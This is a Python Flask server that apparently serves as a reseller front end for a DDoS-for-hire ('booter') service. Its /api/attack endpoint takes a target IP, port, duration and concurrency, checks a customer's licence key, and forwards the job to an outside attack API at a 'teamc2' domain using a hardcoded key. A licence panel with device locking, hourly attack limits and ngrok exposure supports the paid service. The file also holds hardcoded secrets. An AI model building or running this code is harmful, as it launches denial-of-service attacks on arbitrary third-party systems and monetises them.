#!/usr/bin/env python3
"""
Merged API Server - Dummy API + Panel API
Both APIs running on same port 5000
"""

import json
import logging
import requests
import uuid
import threading
import socket
import os
import hashlib
import hmac
from datetime import datetime, timedelta
from flask import Flask, request, jsonify
from flask_cors import CORS
from dotenv import load_dotenv

# Load environment variables
load_dotenv()

# ==================== IMPORTS ====================
from key_manager_mongo import KeyManager
from database import Database

# ==================== CONFIGURATION ====================
API_PORT = 5000

# Dummy API Config
REAL_API_URL = "https://app.teamc2.xyz/api/attack"
REAL_API_KEY = "I5C624"

# Panel API Config
SECRET_KEY = "x7g@1L!8^zP4qT9kR2#yM3uE6$"

# Default limits
DEFAULT_MAX_DURATION = 240
DEFAULT_MIN_DURATION = 30
DEFAULT_MAX_CONCURRENT = 1
DEFAULT_MAX_ATTACKS_PER_HOUR = 300

# Logging
logging.basicConfig(
    format='%(asctime)s - %(levelname)s - %(message)s',
    level=logging.INFO
)
logger = logging.getLogger(__name__)

# Flask app
app = Flask(__name__)
CORS(app)

# In-memory rate limiting
attack_logs = {}

# Store ngrok URL
NGROK_URL = None

# Initialize Key Manager (MongoDB)
key_manager = KeyManager()

# ==================== DATABASE FOR PANEL KEYS ====================
MONGODB_URI = os.getenv("MONGODB_URI")
DATABASE_NAME = os.getenv("DATABASE_NAME", "Noah")
db_instance = Database(MONGODB_URI, DATABASE_NAME, 24)
db = db_instance.db

# ==================== HELPER FUNCTIONS ====================

def get_local_ip():
    """Get local IP address of the server"""
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except:
        return "127.0.0.1"

def get_public_ip():
    """Get public IP address"""
    try:
        response = requests.get('https://api.ipify.org?format=json', timeout=5)
        return response.json()['ip']
    except:
        return "Unable to fetch (check internet)"

def detect_ngrok_url():
    """Detect ngrok URL from local ngrok API"""
    global NGROK_URL
    try:
        response = requests.get('http://localhost:4040/api/tunnels', timeout=2)
        if response.status_code == 200:
            data = response.json()
            for tunnel in data.get('tunnels', []):
                if tunnel.get('proto') == 'https':
                    NGROK_URL = tunnel.get('public_url')
                    return NGROK_URL
    except:
        pass
    return None

def format_time_remaining(expiry_timestamp):
    """Convert expiry timestamp to readable time remaining"""
    now = datetime.now().timestamp()
    remaining = expiry_timestamp - now
    
    if remaining <= 0:
        return "EXPIRED"
    
    days = int(remaining // 86400)
    hours = int((remaining % 86400) // 3600)
    minutes = int((remaining % 3600) // 60)
    seconds = int(remaining % 60)
    
    if days > 0:
        return f"{days}d {hours}h {minutes}m"
    elif hours > 0:
        return f"{hours}h {minutes}m {seconds}s"
    elif minutes > 0:
        return f"{minutes}m {seconds}s"
    else:
        return f"{seconds}s"

def get_app_key_info(key):
    """Get complete app key information from MongoDB"""
    try:
        key_data = db.app_keys.find_one({"key": key})
        if not key_data:
            return None
        
        return {
            'key': key_data.get('key'),
            'duration': key_data.get('duration'),
            'expiry': key_data.get('expiry'),
            'expiry_date': datetime.fromtimestamp(key_data.get('expiry')).strftime('%Y-%m-%d %H:%M:%S'),
            'time_remaining': format_time_remaining(key_data.get('expiry')),
            'max_devices': key_data.get('max_devices', 1),
            'devices': key_data.get('devices', []),
            'used_count': key_data.get('used_count', 0),
            'status': key_data.get('status', 'active'),
            'created_by': key_data.get('created_by'),
            'created_at': key_data.get('created_at').strftime('%Y-%m-%d %H:%M:%S') if key_data.get('created_at') else 'N/A'
        }
    except Exception as e:
        print(f"Error getting app key info: {e}")
        return None

# ==================== DUMMY API ENDPOINTS ====================

@app.route('/api/attack', methods=['GET', 'POST'])
def handle_attack():
    """Main attack endpoint with Key Manager integration"""
    if request.method == 'GET':
        api_key = request.args.get('api_key')
        target = request.args.get('target')
        port = request.args.get('port')
        time = request.args.get('time')
        concurrent = request.args.get('concurrent', 1)
    else:
        data = request.get_json() or {}
        api_key = data.get('api_key') or request.headers.get('X-API-Key')
        target = data.get('target')
        port = data.get('port')
        time = data.get('time')
        concurrent = data.get('concurrent', 1)
    
    logger.info(f"📥 Received attack request: target={target}, port={port}, time={time}")
    
    # Authenticate with Key Manager
    is_valid, result = key_manager.validate_key(api_key)
    
    if not is_valid:
        logger.warning(f"❌ Invalid API key attempt: {api_key} - {result}")
        return jsonify({"success": False, "error": result}), 403
    
    key_data = result
    logger.info(f"✅ Valid API key: Owner={key_data.get('owner')}")
    
    if not all([target, port, time]):
        return jsonify({"success": False, "error": "Missing required parameters"}), 400
    
    try:
        port = int(port)
        time = int(time)
        concurrent = int(concurrent)
    except ValueError:
        return jsonify({"success": False, "error": "Invalid parameter types"}), 400
    
    # Forward to REAL API
    try:
        real_params = {
            "api_key": REAL_API_KEY,
            "target": target,
            "port": port,
            "time": time,
            "concurrent": concurrent
        }
        
        response = requests.get(
            REAL_API_URL,
            params=real_params,
            timeout=30,
            headers={
                'User-Agent': 'Merged-API-Server/1.0',
                'Accept': 'application/json'
            }
        )
        
        attack_id = str(uuid.uuid4())[:8]
        
        if response.status_code == 200:
            return jsonify({
                "success": True,
                "message": "✅ Attack launched successfully!",
                "attack_id": attack_id,
                "target": target,
                "port": port,
                "duration": time,
                "concurrent": concurrent
            })
        else:
            return jsonify({
                "success": False,
                "error": f"Main API error: HTTP {response.status_code}"
            }), response.status_code
            
    except Exception as e:
        logger.error(f"❌ Forwarding error: {e}")
        return jsonify({"success": False, "error": "Cannot connect to main attack server"}), 503

# ==================== PANEL API ENDPOINTS ====================

@app.route('/verify', methods=['POST'])
def verify_key():
    """API endpoint to verify app key"""
    data = request.json
    user_key = data.get('key')
    device_id = data.get('device_id')
    signature = data.get('sig')
    
    # Verify signature
    payload = f"{user_key}-{device_id}"
    expected_sig = hmac.new(SECRET_KEY.encode(), payload.encode(), hashlib.sha256).hexdigest()
    
    if signature != expected_sig:
        return jsonify({"status": False, "message": "Invalid signature"}), 401
    
    try:
        key_data = db.app_keys.find_one({"key": user_key})
        
        if not key_data:
            return jsonify({"status": False, "message": "Invalid key"}), 404
        
        expiry_ts = key_data.get('expiry')
        max_devices = key_data.get('max_devices', 1)
        devices = key_data.get('devices', [])
        used_count = key_data.get('used_count', 0)
        duration = key_data.get('duration')
        
        # Check if key is expired
        if expiry_ts < int(datetime.now().timestamp()):
            db.app_keys.update_one({"key": user_key}, {"$set": {"status": "expired"}})
            return jsonify({"status": False, "message": "Key expired"}), 400
        
        # Check if device already registered
        if device_id in devices:
            return jsonify({
                "status": True,
                "message": "✅ SHADOW AWAKENED",
                "expiry": expiry_ts,
                "duration": duration,
                "time_remaining": format_time_remaining(expiry_ts),
                "device_allowed": True,
                "used_count": used_count,
                "max_devices": max_devices
            })
        
        # Check if can add new device
        if used_count >= max_devices:
            return jsonify({
                "status": False, 
                "message": f"❌ Key already used on {max_devices} devices!"
            }), 400
        
        # Add new device
        devices.append(device_id)
        new_used_count = used_count + 1
        db.app_keys.update_one(
            {"key": user_key},
            {"$set": {"devices": devices, "used_count": new_used_count}}
        )
        
        return jsonify({
            "status": True,
            "message": "✅ SHADOW AWAKENED",
            "expiry": expiry_ts,
            "duration": duration,
            "time_remaining": format_time_remaining(expiry_ts),
            "device_allowed": True,
            "used_count": new_used_count,
            "max_devices": max_devices
        })
        
    except Exception as e:
        return jsonify({"status": False, "message": f"Error: {str(e)}"}), 500

@app.route('/check/<key>', methods=['GET'])
def check_key(key):
    """API endpoint to check key status"""
    info = get_app_key_info(key)
    if not info:
        return jsonify({"status": False, "message": "Key not found"}), 404
    
    return jsonify({
        "status": True,
        "key": info['key'],
        "duration": info['duration'],
        "expiry_date": info['expiry_date'],
        "time_remaining": info['time_remaining'],
        "used_count": info['used_count'],
        "max_devices": info['max_devices'],
        "status": info['status']
    })

@app.route('/api/health', methods=['GET'])
def health():
    """Health check endpoint"""
    return jsonify({
        "status": "healthy",
        "timestamp": datetime.now().isoformat(),
        "real_api": REAL_API_URL,
        "ngrok_url": NGROK_URL or "Not detected",
        "key_manager": "active"
    })

@app.route('/api/stats', methods=['GET'])
def stats():
    """Get API statistics"""
    total_attacks = sum(len(logs) for logs in attack_logs.values())
    unique_ips = len(attack_logs)
    
    return jsonify({
        "success": True,
        "stats": {
            "total_attacks_last_hour": total_attacks,
            "unique_ips": unique_ips,
            "status": "active"
        }
    })

@app.route('/', methods=['GET'])
def home():
    """Home endpoint"""
    return jsonify({
        "status": "running", 
        "message": "Merged API is active - Dummy + Panel",
        "endpoints": {
            "attack": "/api/attack",
            "verify": "/verify",
            "check": "/check/<key>",
            "health": "/api/health",
            "stats": "/api/stats"
        }
    })

# ==================== START FUNCTION ====================

def start_merged_api():
    """Start the merged API server in background thread"""
    global NGROK_URL
    
    # Show server info
    local_ip = get_local_ip()
    public_ip = get_public_ip()
    
    # Try to detect ngrok URL
    print("\n🔍 Checking for ngrok tunnel...")
    for i in range(5):
        ngrok_url = detect_ngrok_url()
        if ngrok_url:
            NGROK_URL = ngrok_url
            break
        import time
        time.sleep(1)
    
    print("\n" + "="*60)
    print("🎯 MERGED API SERVER - STARTING (Dummy + Panel)")
    print("="*60)
    print(f"📡 Local Access: http://localhost:{API_PORT}")
    print(f"🏠 Local Network: http://{local_ip}:{API_PORT}")
    
    if NGROK_URL:
        print(f"🌍 NGROK PUBLIC URL: {NGROK_URL}")
    else:
        print(f"🌍 Public Access: http://{public_ip}:{API_PORT}")
    
    print(f"🔑 Dummy API: /api/attack")
    print(f"🔑 Panel API: /verify, /check/<key>")
    print("="*60)
    
    # Save to file
    with open("merged_api_info.txt", "w") as f:
        f.write("MERGED API SERVER INFO\n")
        f.write("="*50 + "\n")
        f.write(f"Local Access: http://localhost:{API_PORT}\n")
        f.write(f"Local Network: http://{local_ip}:{API_PORT}\n")
        if NGROK_URL:
            f.write(f"\n⭐ NGROK URL: {NGROK_URL}\n")
        f.write(f"\nEndpoints:\n")
        f.write(f"  Attack: {NGROK_URL}/api/attack?api_key=KEY&target=IP&port=PORT&time=TIME\n")
        f.write(f"  Verify: {NGROK_URL}/verify\n")
        f.write(f"  Check: {NGROK_URL}/check/KEY\n")
    
    print(f"\n✅ Info saved to: merged_api_info.txt")
    
    if NGROK_URL:
        print(f"\n⭐ NGROK URL: {NGROK_URL}")
    
    print("\n🚀 Starting Flask server...")
    
    # Start Flask server in thread
    def run_flask():
        app.run(host='0.0.0.0', port=API_PORT, debug=False, use_reloader=False, threaded=True)
    
    api_thread = threading.Thread(target=run_flask, daemon=True)
    api_thread.start()
    
    return api_thread

if __name__ == "__main__":
    start_merged_api()
    try:
        while True:
            import time
            time.sleep(1)
    except KeyboardInterrupt:
        print("\n🛑 Merged API stopped")